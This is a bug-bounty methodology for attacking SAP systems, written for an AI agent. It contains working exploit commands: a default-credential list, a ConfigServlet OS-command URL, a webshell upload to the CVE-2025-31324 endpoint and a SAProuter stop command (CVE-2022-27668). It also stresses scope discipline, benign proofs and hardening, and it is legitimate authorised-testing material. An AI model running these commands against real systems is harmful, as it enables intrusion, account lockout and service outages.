---
technology: "SAP"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1 (upstream-only new unit; enriched 2026-12-03)
source: "rewritten from HackTricks (src/network-services-pentesting/pentesting-sap.md; src/network-services-pentesting/3299-pentesting-saprouter.md), CC BY-NC 4.0, accessed 2026-11-13"
status: upstream-only
last-refresh: 2026-12-03
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference plus primary sources. Verified 2026-11-13: Metasploit SAP module names checked against the rapid7/metasploit-framework source tree (scanner/sap/sap_* and exploit/multi/sap/* — all module names cited below exist); default credentials cross-checked against the mySapAdventures repo (the upstream of that section); CVE-2022-27668 verified against the SEC Consult primary advisory (SAP Note 3158375; 0.0.0.0 NI_ROUTE loopback bypass; ROUTER_ADM effects; affected-version list; saprouttab prerequisite; workaround). pysap example scripts (router_portfw.py, router_admin.py) confirmed in the advisory PoC. Enrichment 2026-12-03 (toward the FastAPI methodology standard): added current-year AS Java RCE techniques, gateway-ACL and trusted-RFC INSECURE/HARDENED config pairs, scope-discipline guidance, a verified CVE table, a coverage closeout, and a References trail. Sources consulted and grounded: CVE-2025-31324 (SAP Note 3594142; /developmentserver/metadatauploader unauth upload; JSP webshells dropped under j2ee/cluster/apps/sap.com/irj/servlet_jsp/irj/root; presence check via /nwa/sysinfo for VCFRAMEWORK.SCA; disable via Note 2501341) — Rapid7 ETR blog + NVD + CSA Singapore AL-2025-040; CVE-2025-42999 (SAP Note 3604119; Visual Composer insecure deserialization, CWE-502, chains with 31324) — NVD + Arctic Wolf; CVE-2025-42944 (SAP Note 3634501; NetWeaver RMI-P4 unauth deserialization, Sept 2025 patch day, SERVERCORE 7.50) — NVD + CSA Singapore AL-2025-090 + SecurityWeek; CVE-2025-0055/0056/0059 (SAP GUI input-history weak/no encryption, CWE-497, Jan 2025) — NVD + Infosecurity-Magazine/Pathlock; gateway ACL semantics (gw/reg_info→reginfo, gw/sec_info→secinfo, gw/acl_mode 0=no restriction/1=same-system, ms/acl_info) — help.sap.com gateway docs; P4 port 5NN04 (50004) — help.sap.com AS Java port table. Companion overview: [[sap|SAP]]."
---

# SAP bug bounty methodology

Target model: a SAP landscape (SID, instances NN) discovered through ports or OSINT, attacked through SAProuter pivots, web surfaces on :50000, the thick SAP GUI client, and RFC once authenticated. Authorization matters: default-credential testing and command-execution modules hit *production business systems* — scope explicitly, and prefer read-only enumeration modules first.

The single most productive sentence here: **on a SAP estate the perimeter is a thin shell around a flat, over-trusted interior.** One unauthenticated AS Java component, one default `SAP*`, or one wildcard `saprouttab`/`reginfo` entry does not give you a single box — it gives you RFC trust, OS command execution, and the database behind the whole business. Treat every finding below as a potential pivot, not an endpoint.

## Where the money is (triage priority)

Work a fresh target in this order; the top three are where the current-year payouts concentrate.

| Priority | Class | Typical SAP shape | Typical severity |
|---|---|---|---|
| 1 | Unauth AS Java RCE (current) | Visual Composer `/developmentserver/metadatauploader` upload → JSP webshell (CVE-2025-31324, chained CVE-2025-42999); RMI-P4 `:5NN04` deserialization (CVE-2025-42944) | Critical |
| 2 | SAProuter pivot + admin | `:3299` wildcard `saprouttab` → internal port scan/proxy; CVE-2022-27668 `ROUTER_ADM` on vulnerable versions | High–Critical |
| 3 | Default credentials on prod | `SAP*:06071992`, `DDIC:19920706`, delivery users (P1 on Bugcrowd VRT) | Critical |
| 4 | Gateway / message-server ACL bypass | permissive `gw/reg_info`/`gw/sec_info`/`ms/acl_info` → register rogue external server → OS command exec (10KBLAZE class) | Critical |
| 5 | Legacy AS Java RCE | ConfigServlet `/ctc` `EXECUTE_CMD`; Invoker-servlet / old dispatcher bugs | Critical |
| 6 | RFC abuse + lateral movement | `RFC_READ_TABLE` dump, `SXPG_*` command exec, SM59 trusted-destination hop | Critical |
| 7 | Profile-parameter weakness | `auth/rfc_authority_check<2`, `login/min_password_lng<8`, `snc/enable=0` (full table in Phase 5) | Medium–High |
| 8 | Pre-auth info disclosure | `/sap/public/info` RFC_SYSTEM_INFO, Host Agent `GetComputerSystem`, SAProuter banner | Info–High |
| 9 | Thick-client / local exposure | SAP GUI input-history weak encryption (CVE-2025-0055/-0056/-0059); DIAG over plaintext | Low–Medium |

Phases 1–2 build the map; Phases 3–7 are where impact lives; Phase 8 rounds out coverage.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| AS Java Visual Composer `/developmentserver/metadatauploader` | component present (`VCFRAMEWORK.SCA`) | yes | unauth file upload → JSP webshell RCE (CVE-2025-31324, chained CVE-2025-42999) — Critical |
| AS Java P4 / RMI `:5NN04` | reachable | yes | insecure deserialization → RCE (CVE-2025-42944) — Critical |
| SAP Gateway `:33NN` reg_info/sec_info | permissive ACL | yes | register rogue external server → OS command execution (10KBLAZE class) — Critical |
| SAProuter :3299 | reachable | yes | internal map + pivot; CVE-2022-27668 admin commands on vulnerable versions — High/Critical |
| Host Agent :1128/:1129 SOAP | reachable | mostly | host/OS/DB/instance disclosure (`GetComputerSystem`) — Info/High |
| `/sap/public/info` | ICM reachable | yes | RFC_SYSTEM_INFO: SID, kernel, DB engine, OS, IPs — Info |
| Port GUI :32NN / web :5NN00 | reachable | no | default-credential login (P1 on prod per Bugcrowd VRT) → full ERP — Critical |
| ConfigServlet `/ctc` | legacy unpatched AS Java | yes | `EXECUTE_CMD` OS command execution — Critical |
| SOAP RFC endpoints | reachable + (weak) auth | partly | `RFC_READ_TABLE` dump, `SXPG_*` command execution — Critical |
| SM59 trusted RFC | authenticated in one system | no | lateral movement into trusting systems — Critical |
| SAP GUI input history | local file access | n/a | cleartext/weak-crypto recovery of typed usernames, account numbers (CVE-2025-0055/-0056/-0059) — Low/Medium |

## Phase 1 — discovery and OSINT

- Scope first: application brief, hostnames, instance numbers for SAP GUI (`sapgui HOST NN`).
- OSINT dorks for internet-facing stacks: `inurl:50000/irj/portal`, `inurl:IciEventService/IciEventConf`, `inurl:/wsnavigator/jsps/test.jsp`, `inurl:/irj/go/km/docs/`; search-engine queries for `sap portal`, `SAP Netweaver`, `SAP J2EE Engine`; `port:3299 !HTTP Network packet too big` for routers.
- nmap the full port map; derive instance numbers from `32NN`/`33NN`/`5NN13`/`5NN14` patterns; SAP Host Agent answers on 1128 (HTTP) / 1129 (HTTPS).
- Web fuzzing with the SecLists SAP wordlists (`urls-SAP.txt`, `SAP.fuzz.txt`, `sap.txt`) against ICM paths.
- Metasploit service sweep:

```text
use auxiliary/scanner/sap/sap_service_discovery
set RHOSTS 198.51.100.10
set INSTANCES 00-01
run
# expected: a per-port table resolving the instance, e.g.
#   198.51.100.10:3200  SAP Dispatcher sapdp00 OPEN
#   198.51.100.10:3300  SAP Gateway    sapgw00 OPEN
#   198.51.100.10:50000 SAP ICM HTTP           OPEN
#   198.51.100.10:50013 SAP sapstartsrv        OPEN
# the instance number NN (here 00) is the Rosetta stone — every other port resolves from it
```

Decision point: once `NN` is known, the whole instance surface is deterministic (dispatcher `32NN`, gateway `33NN`, ICM `5NN00`, sapcontrol `5NN13/14`, **P4 `5NN04`**, message server `36NN`). Confirm the AS Java stack is present — only Java stacks carry the current-year metadatauploader and P4 RCE surfaces — by checking whether `5NN00` serves `/irj/portal` or `/nwa`.

A focused nmap with a version probe both maps ports and fingerprints SAProuter in one pass:

```bash
nmap -Pn -p 3200-3299,3300-3399,3600-3699,5000-5999,1128,1129 -sV 198.51.100.10
# evidence to capture: the open-port list, instance number derivation, and any
# "SAProuter <ver> on '<host>'" banner on 3299 (feeds the Phase 7 version gate)
```

**Evidence for Phase 1:** the raw scan output, the derived `SID`/`NN`, and a one-line stack verdict (AS ABAP, AS Java, or dual-stack). This map is the diff baseline for everything that follows.

## Phase 2 — pre-auth enumeration

- Host Agent / sapcontrol: `GET /SAPHostControl/?wsdl`, `GET /SAPControl/?wsdl`, then `GetComputerSystem` — hostname, OS, database, installed instances, network interfaces. Metasploit automates the read: `auxiliary/scanner/sap/sap_hostctrl_getcomputersystem`.
- ICF: `http://TARGET:50000/sap/public/info` returns the `RFC_SYSTEM_INFO` XML; reconcile with Host Agent output to build the attack graph before any login.

```bash
curl -s http://198.51.100.10:50000/sap/public/info
# expected (abridged) — a single unauthenticated XML doc:
#   <RFCSYSID>PRD</RFCSYSID>        system ID (SID)
#   <RFCSAPRL>753</RFCSAPRL>        kernel/release
#   <RFCDBSYS>HDB</RFCDBSYS>        database engine (HDB=HANA, ORA, MSS, DB6…)
#   <RFCOPSYS>Linux</RFCOPSYS>      host OS
#   <RFCIPADDR>10.0.0.5</RFCIPADDR> internal IP — pivot/host-header intel
```

- **AS Java RCE pre-flight (feeds Priority 1).** Before any login, fingerprint the two current-year Java RCE surfaces so you can prioritise them:

```bash
# Visual Composer component present? (the CVE-2025-31324/42999 precondition)
curl -s http://198.51.100.10:50000/nwa/sysinfo | grep -i VCFRAMEWORK
# non-empty => VCFRAMEWORK.SCA installed; the metadatauploader surface is live

# Does the vulnerable endpoint answer unauthenticated? (benign reachability probe only)
curl -s -o /dev/null -w '%{http_code}\n' \
  http://198.51.100.10:50000/developmentserver/metadatauploader
# a non-404 (often 200/405/500) on an unauthenticated GET = reachable surface -> Phase 4b
# a 404 = component absent or path-restricted (SAP interim mitigation blocks this path)

# P4/RMI reachable? (CVE-2025-42944 precondition)
nmap -Pn -p 50004 -sV 198.51.100.10   # 5NN04; open P4 = deserialization surface -> Phase 4b
```

- SAProuter reachability → jump to Phase 7.

**Evidence for Phase 2:** the `/sap/public/info` XML saved verbatim, the `GetComputerSystem` SOAP response, and a yes/no for each of the three Priority-1 surfaces. Report the pre-auth disclosure itself (SID, kernel, DB, internal IPs) as an Info/Low finding even if nothing else lands — it is a real information-exposure issue and it frames the rest of the report.

## Phase 3 — authentication (default credentials)

Try only in authorized scope; production default credentials are P1 (Bugcrowd VRT: Server Security Misconfiguration | Using Default Credentials | Production Server). Core canon (`user:password:clients`):

```text
# kernel superuser — historically the highest-impact default
SAP*:06071992:*        SAP*:PASS:*
# delivery/technical users
DDIC:19920706:000,001           # SAP_ALL-bearing
EARLYWATCH:SUPPORT:066
TMSADM:PASSWORD:000             TMSADM:$1Pawd2&:000
SAPCPIC:ADMIN:000,001
IDEADM:admin:*                  # IDES demo systems only
# Solution Manager and satellites
SOLMAN_ADMIN:init1234:*         SAPSUPPORT:init1234:*
# developer/trial editions (per release): DidNPLpw2014, Appl1ance, Down1oad
DEVELOPER:abCd1234:001          BWDEVELOPER:abCd1234:001
```

Also password-guess `<SID>adm` at the OS layer where allowed — noting lockout controls may apply. If GUI traffic can be captured while you authenticate, check for credentials over plain HTTP/DIAG without SNC/SSL (Wireshark plus the SecureAuth Labs SAP dissection plug-in or the Positive Research DIAG plugin); weak login over HTTP rates P3 on the VRT.

**Discipline — this is the step most likely to cause damage.** `login/fails_to_user_lock` (default 5) locks the account after a handful of failures: on a production system, spraying the canon across every client *locks out real users and `SAP*` itself*, which is both a denial of service and an instant tell. Rules:

- Test **one credential pair per account per client**, and only the small canon above — never a wordlist. The value of SAP defaults is that they are *default*, not guessable.
- Try the most-likely clients first (`000`, `001`, then `066` for `EARLYWATCH`); stop the moment one works.
- Confirm a hit with a single read action (e.g. transaction `SU01D` display, or `RFC_SYSTEM_INFO` over an authenticated RFC) — do not immediately run SAP_ALL actions.

```text
# Metasploit login check — restrained: canon only, one pass
use auxiliary/scanner/sap/sap_web_gui_brute_login     # or sap_soap_rfc_brute_login for RFC
set RHOSTS 198.51.100.10
set CLIENT 001
set USERPASS_FILE sap_default_canon.txt               # the ~10 pairs above, NOT rockyou
set STOP_ON_SUCCESS true
run
# expected on a hit: "[+] 198.51.100.10:50000 - Login SUCCESSFUL: SAP*:06071992 (client 001)"
# expected on a miss: "[-] ... FAILED" — if you see repeated "user is locked", STOP: you are causing DoS
```

**Evidence for Phase 3:** the exact credential, client, and surface that authenticated, plus one screenshot of a low-impact post-login read (user list or system-info). Note in the report that you did *not* escalate. Production default credentials are the P1 finding; the proof is "I logged in", not "I ran commands".

## Phase 4 — SAP GUI (thick client) abuse

- Connect: `sapgui HOST NN`.
- Privilege-escalation audit via transaction codes reachable by low-privilege users: `SU01`/`SU01D` (create/display users), `SU10` (mass maintenance), `SU02` (profiles), `SM19` (security audit config), `SE84` (authorization info system).
- Look for OS command/script execution from dialog users, and XSS in the BAPI Explorer.
- WebDynpro user disclosure (ERPSCAN-16-010): open `/webdynpro/resources/sap.com/.../JWFTestAddAssignees`, click Choose → Search — user listing on misconfigured 7.4 portals.
- Classic unauth RCE on old AS Java stacks — ConfigServlet:

```text
http://TARGET:50000/ctc/servlet/com.sap.ctc.util.ConfigServlet?param=com.sap.ctc.util.FileSystemConfig;EXECUTE_CMD;CMDLINE=uname -a
```

## Phase 4b — AS Java / NetWeaver Java RCE surfaces (current)

This is where the 2025 payouts live. Two unauthenticated RCE classes on NetWeaver AS Java, both confirmed exploited in the wild, both gated only by "is the component reachable" (checked in Phase 2).

### Visual Composer Metadata Uploader — CVE-2025-31324 (+ CVE-2025-42999 chain)

An unauthenticated `POST` to `/developmentserver/metadatauploader` on the Visual Composer dev server is a missing-authorization unrestricted file upload (CWE-434, CVSS 10.0, SAP Note **3594142**). Uploaded JSP lands in the portal's servlet root and executes as the SAP service account. The May 2025 follow-up CVE-2025-42999 (insecure deserialization, CWE-502, SAP Note **3604119**) is the deserialization path the first patch left reachable — the two chain into reliable pre-auth RCE, which is why an estate patched for only one is still in scope.

Precondition (from Phase 2): `/nwa/sysinfo` shows `VCFRAMEWORK.SCA` **and** the endpoint is not 404. Webshells observed in the wild land under:

```text
j2ee/cluster/apps/sap.com/irj/servlet_jsp/irj/root/      # reachable as /irj/<name>.jsp
j2ee/cluster/apps/sap.com/irj/servlet_jsp/irj/work[/sync]
# in-the-wild names: helper.jsp, cache.jsp, and random 8-char names (e.g. cglswdjp.jsp)
```

**State-changing — gate it explicitly.** Dropping a webshell writes a file to a production business server; do it only under written authorization that permits write/RCE PoC, and when you do, upload a single **benign marker** (a JSP that prints a fixed nonce), retrieve it once to prove execution, then delete it. Never upload a functional shell, never chain to OS actions, and record the full path you wrote so the defender can confirm cleanup.

```bash
# 1) benign PoC marker (authorized engagements only) — content is a fixed string, not a shell
curl -s -X POST \
  'http://198.51.100.10:50000/developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1' \
  --data-binary @poc_marker.jsp
# 2) prove execution, then immediately delete the artifact
curl -s http://198.51.100.10:50000/irj/poc_marker.jsp     # expect your fixed nonce echoed
```

Lower-risk confirmation when write-PoC is **not** authorized: the Phase-2 reachability probe (unauthenticated non-404 on the endpoint) plus the `VCFRAMEWORK.SCA` version is enough to report a Critical "unauthenticated reachable metadatauploader on vulnerable VCFRAMEWORK" — frame impact by reference to the public CVE, no shell needed. Detection/evidence for the defender: ICM access logs showing `POST /developmentserver/metadatauploader`, and any `.jsp`/`.class` in the `irj/root|work` directories above (SAP's guidance: treat those as malicious). Mitigation to recommend: Note 3594142 + 3604119, or disable Visual Composer per Note **2501341**, or block the path at the ICM/proxy.

### RMI-P4 insecure deserialization — CVE-2025-42944

An unauthenticated attacker submitting a crafted serialized payload to the open **P4 port (`5NN04`, e.g. 50004)** reaches a deserialization sink in AS Java (CWE-502, CVSS 10.0, SAP Note **3634501**, Sept 2025 patch day, `SERVERCORE 7.50`). Exploitation is a Java gadget-chain (ysoserial-style) and is **destructive/high-risk** — it executes code in the server JVM. Treat actual gadget delivery as explicit-authorization-only and prefer to stop at the reachability + version evidence:

```bash
nmap -Pn -p 50004 -sV 198.51.100.10
# evidence: P4 OPEN + AS Java version; report as Critical by reference to CVE-2025-42944
# do NOT fire a deserialization gadget on a production JVM without written RCE authorization
```

**Evidence for Phase 4b:** the reachability proof, the component/version, and (only if authorized and performed) the benign-marker request/response pair and the cleanup confirmation. These are the highest-severity, lowest-noise findings on a modern SAP target — one request proves the surface.

## Phase 5 — profile parameter audit (authenticated)

Query values in transaction `RSPFPAR` (enter the parameter name, read current vs. default), or export the profile XML and run SAPPV (`./SAPPV.sh EXPORT.xml`) against it. Evidence: screenshot each flagged parameter's current value, and note whether it is set in the instance profile or defaulted. Unsafe-value classics:

| Parameter | Red line | Meaning |
|---|---|---|
| `auth/rfc_authority_check` | `<2` | RFC authority-check level too lax |
| `auth/no_check_in_some_cases` | `Y` | authorization checks bypassed in some cases |
| `auth/object_disabling_active` | `Y` | object deactivation permitted |
| `bdc/bdel_auth_check` | `FALSE` | BDC delete authorization not enforced |
| `gw/reg_no_conn_info` | `<255` | gateway registration without connection info |
| `icm/security_log` | `2` | ICM security logging weakened |
| `login/min_password_lng` | `<8` | short passwords allowed |
| `login/fails_to_user_lock` | `<5` | lockout after too few attempts is absent |
| `login/password_expiration_time` | `>90` | stale passwords |
| `login/no_automatic_user_sapstar` | `0` | automatic SAP* user assignment active |
| `rfc/reject_expired_passwd` | `0` | expired passwords accepted for RFC |
| `rsau/enable` | `0` | security audit log off |
| `service/protectedwebmethods` | `SDEFAULT` | SOAP web methods unprotected |
| `snc/enable` | `0` | Secure Network Communication off |
| `ucon/rfc/active` | `0` | Unified Connectivity inactive |

### Gateway and message-server ACLs (the 10KBLAZE class)

The gateway's registration ACL decides whether an outsider can register a rogue "external program" and have the gateway launch OS commands for them — the root of the 10KBLAZE-era unauthenticated RCE (older toolset, one line of context). The relevant controls are the `gw/reg_info`→`reginfo` and `gw/sec_info`→`secinfo` ACL files, `gw/acl_mode` (0 = no restriction, do not use in production; 1 = external/registered servers permitted only within the same system), and `ms/acl_info` for the message server. A missing or wildcard ACL is the finding.

```text
# INSECURE reginfo — a wildcard permit lets any host register any program; the gateway
# will then start/dispatch it, turning registration into remote OS command execution.
P TP=* HOST=* ACCESS=* CANCEL=*

# HARDENED reginfo — explicit allow for known programs/hosts, default-deny last.
P TP=sapxpg HOST=app.example.com,10.0.0.5 ACCESS=internal CANCEL=internal
D TP=*     HOST=*                                        # deny everything else
# plus: gw/acl_mode = 1, ms/acl_info populated, gw/reg_no_conn_info bitmask >= 255
```

Probe non-destructively with Metasploit's read-only checks before anything active: `auxiliary/scanner/sap/sap_gateway_bypass` / the gw/ms monitor modules report whether the ACL is open. Registering an external server (`registerExtServer`, bizploit) or running OS commands through it is **state-changing OS execution on production** — explicit authorization only, single proof, no payload beyond `id`/`uname`. Evidence: the ACL contents (or the "no ACL" condition) and, if authorized, one benign command echo.

## Phase 6 — RFC abuse and lateral movement

- `SM59`: inventory stored credentials and trusted destinations. A foothold in a lower-tier system pivots to better-trusted ones via trusted RFC links (SolMan, BW, PI/PO, transport landscapes keep long-lived trust).
- Remote-enabled function modules to test once connected: `RFC_READ_TABLE` (data extraction), `RFC_PING` (discovery/callback), `SXPG_CALL_SYSTEM` / `SXPG_COMMAND_EXECUTE` (OS commands with an over-privileged user).
- Callback abuse: control one side of a trust pair and validate whether attacker-controlled callback functions execute on the caller — check the destination's allowlist and `rfc/callback_security_method` enforcement.
- Legacy AS Java with DB read access: `UME_STRINGS` password records with `{SHA-512, 10000, 24}`-style metadata — offline audit within scope only.

The lateral-movement primitive is the stored-credential / trusted destination in SM59. The dangerous configuration is a destination that caches a high-privilege user's logon, or a trusted-system link whose target does not enforce an authority check on the inbound call:

```text
# INSECURE SM59 destination — connection type 3 (ABAP), stored logon of a SAP_ALL user,
# "current user" OFF: anyone who can trigger the destination runs AS that user on the target.
DEST = PRD_ADMIN   TYPE=3   HOST=prd.example.com   USER=BATCHADMIN  PASSWORD=<stored>
                   Trust=  (none)   SNC=off

# HARDENED — trusted-system RFC with no stored password, authority checked on the callee,
# SNC on, and a dedicated low-privilege technical user scoped to exactly what it needs.
DEST = PRD_LINK    TYPE=3   HOST=prd.example.com   "Current User"=X   Trust=Yes
                   SNC=on   (callee enforces S_RFCACL + object-level S_RFC checks)
```

**Discipline on OS-command modules.** `SXPG_CALL_SYSTEM` / `SXPG_COMMAND_EXECUTE` run OS commands on a production application server. Prove the primitive with a single read-only command (`id`, `whoami`, `hostname`) and stop; do not stage tools, write files, or chain. `RFC_READ_TABLE` can dump arbitrary tables (`USR02` password hashes, `T000` clients) — read *one* benign row (e.g. a single `T000` record) as proof of the data-extraction capability rather than exfiltrating business data. Evidence for Phase 6: the destination config (or the authenticated `RFC_SYSTEM_INFO` of the *trusting* system you reached), plus the single-command/single-row proof.

## Phase 7 — SAProuter pivot (section)

```text
use auxiliary/scanner/sap/sap_router_info_request     # router/config details
use auxiliary/scanner/sap/sap_router_portscanner      # scan THROUGH the router
  set INSTANCES 00-50
  set PORTS 32NN            # or MODE TCP + PORTS 80,32NN for ACL mapping
# run ANY module through the router tunnel:
use auxiliary/scanner/sap/sap_hostctrl_getcomputersystem
  set Proxies sapni:198.51.100.10:3299
  set RHOSTS 198.51.100.18     # internal target, reached via router
```

- Where the router answers nothing, blind-enumerate internal hostnames by guessing and observing route attempts.
- CVE-2022-27668 (SAP Note 3158375; stand-alone 7.22/7.53, kernels 7.49/7.77/7.81/7.85–7.88): with a `saprouttab` `P`/`S` entry allowing port 3299 to wildcard targets, tunnel `NI_ROUTE` to **0.0.0.0:3299** (127.0.0.1 is filtered; 0.0.0.0 is not) to reach the router's own loopback, then send `ROUTER_ADM` packets — stop the router, change trace level, kill connections — no `-X` flag needed:

```bash
python router_portfw.py -d 198.51.100.10 -p 3299 -t 0.0.0.0 -r 3299 -a 127.0.0.1 -l 3299 -v   # build the loopback tunnel
python router_admin.py -s -d 127.0.0.1 -p 3299                                               # admin packet: stop the router
```

- Report package: patch per Note 3158375, delete wildcard (`*`) targets from `saprouttab` `P`/`S` entries, no `-X`, filter 3299 at the perimeter, monitor `dev_rout` for `ROUTER_ADM`/`NI_ROUTE`→0.0.0.0.
- Version fingerprinting: add a custom nmap probe (TCP, ports 3299, match `SAProuter ([\d.]+)`) or `--script=banner` — versions leak `SAProuter <ver> on '<host>'`.

The underlying misconfiguration is a permissive route-permission table. The wildcard entry is both the pivot enabler and the CVE-2022-27668 precondition:

```text
# INSECURE saprouttab — wildcard permit: any source may route to any host/service
# through the router. This is the open-pivot condition AND the loopback-admin precondition.
P * * *

# HARDENED saprouttab — SNC-authenticated, explicit source->target->service, default-deny.
KT "p:CN=router.example.com, OU=..., O=Example, C=US"
P 198.51.100.0/24 10.0.0.5 3200          # only this source, this host, this service
D * * *                                   # deny everything else, including port 3299 targets
```

**Discipline — `ROUTER_ADM` is a DoS button.** The CVE-2022-27668 admin packets include *stop the router*, *change trace level*, and *kill connections* — running "stop" on a production router cuts the enterprise's SAP support access and is a denial of service. For a bounty, prove reachability of the loopback-admin channel (the 0.0.0.0 tunnel builds, an *information* `ROUTER_ADM` such as a trace/info query is accepted) and **stop short of the disruptive commands** unless the program explicitly authorises a controlled availability test on a non-production router. Evidence: the affected version from the banner, the tunnel-built confirmation, and the benign admin-packet response — not a stopped router.

## Phase 8 — automated assessment

- bizploit (with the SAP-Stuff semi-automation script) covers discovery; its `vulnassess` plugin chain adds credential bruteforce (`bruteLogin` with `tryHardcodedSAPStar True`, `tryUserAsPwd True`), external-server registration (`registerExtServer`), RFC privilege checks (`checkRFCPrivs` with `checkExtOSCommands True`), and ICM admin probing (`icmAdmin` on `/sap/admin`).
- Exploit-DB for stack-specific public exploits; Metasploit carries the full family (`search sap`) — dispatcher/portal/SOAP-RCE exploits and the `sap_mgmt_con_*` management-console scanners, all module names above verified in the framework tree.

## Decision points

- AS Java present (`/irj`, `/nwa`) → the Priority-1 RCE pre-flight (Phase 2) runs before anything else; a reachable metadatauploader or open P4 is the highest-value, lowest-noise finding and outranks credential testing.
- Router first: 3299 visible → pivot-scan internals (Phase 7) before touching logins.
- Any login works → parameter audit (Phase 5) + SM59/RFC (Phase 6) outrank web fuzzing for impact.
- Legacy AS Java on :50000 → ConfigServlet and `/wsnavigator` before generic OWASP testing.
- Gateway/message-server ACL open (Phase 5) → register-server RCE is a one-shot critical, but it is OS execution — gate the active step.
- Old kernels/dispatchers → check Exploit-DB for buffer-overflow era bugs (SAPLPD, dispatcher DiagTraceR3Info, BusinessObjects).

## Tool mapping (named in prose)

Metasploit (sap_service_discovery, sap_router_* , sap_hostctrl_getcomputersystem, sap_mgmt_con_*, sap_soap_rfc_* — verified module set); bizploit with the SAP-Stuff script for landscape assessment; PowerSAP (Airbus Seclab) for PowerShell-driven checks; pysap (OWASP/SecureAuth) for NI/Router/Diag/RFC packet crafting and the CVE-2022-27668 PoC path; SAPPV for parameter-dump validation; the gelim nmap-erpscan scripts for extra NSE discovery; SecLists SAP wordlists; Wireshark with the SecureAuth Labs and Positive Research DIAG dissectors.

## Noise and scope discipline (what NOT to do at volume)

SAP targets are production business systems; the techniques here are high-impact and some are irreversible. Every test above is single-request / single-proof by design. The failure modes that get an engagement pulled:

- **Credential spraying.** `login/fails_to_user_lock` locks accounts after a handful of failures — spraying a wordlist locks real users and `SAP*` itself (DoS). Canon-only, one pair per account per client, stop on first success (Phase 3).
- **Dropping functional webshells.** The metadatauploader write is RCE on prod; upload a benign fixed-nonce marker, retrieve once, delete, record the path — never a working shell, never a chain to OS actions (Phase 4b).
- **Deserialization gadgets on prod JVMs / dispatchers.** P4 (CVE-2025-42944) and RMI gadget chains execute in the server JVM and can crash it. Stop at reachability + version unless RCE is explicitly authorised on a non-prod instance.
- **`ROUTER_ADM` disruptive commands.** "Stop router", "kill connections", "change trace" cut enterprise SAP support access — a DoS. Prove the channel with an info packet; never stop a production router (Phase 7).
- **`SXPG_*` beyond a single read command, and bulk `RFC_READ_TABLE` dumps.** One `id`/`uname`, one benign `T000` row — not business data exfiltration (Phase 6).
- **Registering external servers.** `registerExtServer` turns a gateway-ACL gap into live OS execution — gate the active step, benign command only (Phase 5).
- **Automated vulnassess chains against prod.** bizploit/Metasploit sweeps that include bruteforce, register-server, and command-exec plugins will trip lockouts and write to systems — run read-only discovery modules first, enable active plugins only with explicit authorization and a single pass.

Rule of thumb: on SAP, a *reachability + version* proof for a known-exploited CVE is usually a Critical on its own. Reach for the destructive PoC only when the program's rules of engagement name it, and never at volume.

## Verified CVE quick table

Current-year advisories that define a live technique, plus the two load-bearing older ones. Each verified against NVD / SAP Notes / the cited primary sources (2026-12-03). SAP Notes sit behind SAP login; the CVE and component facts are from the public advisory databases.

| CVE | Component | Technique | Note / fix | Pre-auth? |
|---|---|---|---|---|
| CVE-2025-31324 | AS Java Visual Composer (VCFRAMEWORK) | `POST /developmentserver/metadatauploader` unrestricted upload → JSP webshell RCE (CVSS 10, exploited in the wild) | SAP Note 3594142 (or disable via 2501341) | yes |
| CVE-2025-42999 | AS Java Visual Composer | Insecure deserialization (CWE-502) left reachable after 31324 patch; chains with 31324 for reliable pre-auth RCE | SAP Note 3604119 | chains |
| CVE-2025-42944 | AS Java RMI-P4 (SERVERCORE 7.50) | Unauthenticated deserialization via crafted payload to P4 port `5NN04` (CVSS 10, Sept 2025 patch day) | SAP Note 3634501 | yes |
| CVE-2025-0055 | SAP GUI for Windows | Input-history file encrypted with reversible static XOR → recover typed usernames/account numbers (CWE-497, local) | SAP Jan-2025 patch (GUI Win 8.00 PL9) | local |
| CVE-2025-0056 | SAP GUI for Java | Input history stored as serialized objects with no encryption | SAP Jan-2025 patch (GUI Java 7.80 PL9 / 8.10) | local |
| CVE-2025-0059 | NetWeaver ABAP (SAP GUI for HTML) | Input-history disclosure variant for the HTML client | SAP Jan-2025 patch day | local |
| CVE-2022-27668 | SAProuter (standalone 7.22/7.53; kernels 7.49/7.77/7.81/7.85–7.88) | `NI_ROUTE` to 0.0.0.0:3299 bypasses loopback filter → unauthenticated `ROUTER_ADM` admin packets (no `-X` needed) | SAP Note 3158375 | yes |
| Gateway ACL (10KBLAZE class) | SAP Gateway / Message Server | Permissive `reginfo`/`secinfo`/`ms/acl_info` → register rogue external server → OS command execution | hardening Notes; set `gw/acl_mode=1` | yes |

Older buffer-overflow-era bugs (SAPLPD, dispatcher `DiagTraceR3Info`, BusinessObjects) remain worth an Exploit-DB check on ancient kernels but are archaeology — one line of context, not the product.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. For each, record the method, the request, the result, and the boundary you did not cross so any residual-risk note stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated AS Java component yields RCE | metadatauploader is 404/auth-gated **and** VCFRAMEWORK is patched/absent **and** P4 is closed or patched (Phase 2 / 4b) |
| The perimeter SAProuter pivots into the interior | `saprouttab` has no wildcard permit; routes to internal hosts/services are refused (Phase 7) |
| The router's own admin channel is reachable | `NI_ROUTE`→0.0.0.0:3299 is filtered or the version is patched for CVE-2022-27668 (Phase 7) |
| A default credential opens a production system | the canon fails in clients 000/001/066 on every reachable surface (Phase 3) |
| An outsider can register a program and run OS commands | `gw/acl_mode=1`, `reginfo`/`secinfo` default-deny, `ms/acl_info` populated (Phase 5) |
| Pre-auth surfaces leak the system model | `/sap/public/info` and Host Agent SOAP are restricted or return nothing useful (Phase 2) |
| A foothold laterally reaches a better-trusted system | no SM59 destination stores privileged logons; trusted links enforce `S_RFCACL`/`S_RFC` on the callee (Phase 6) |
| Credentials/data cross the wire in the clear | DIAG/HTTP/RFC traffic on observable segments is SNC/TLS-protected (Phase 3 capture) |

The claims you can rarely close from outside without local or authenticated access: the SAP GUI input-history exposure (needs the victim's user directory) and the full RFC trust graph (needs a foothold). Name those as follow-ups requiring the relevant access, not as "not vulnerable".

## References

Primary sources consulted for the 2026-12-03 enrichment (CVE/component facts are from public advisory databases; SAP Notes themselves require SAP login):

- NVD, CVE-2025-31324 (Visual Composer Metadata Uploader unrestricted upload) — https://nvd.nist.gov/vuln/detail/CVE-2025-31324
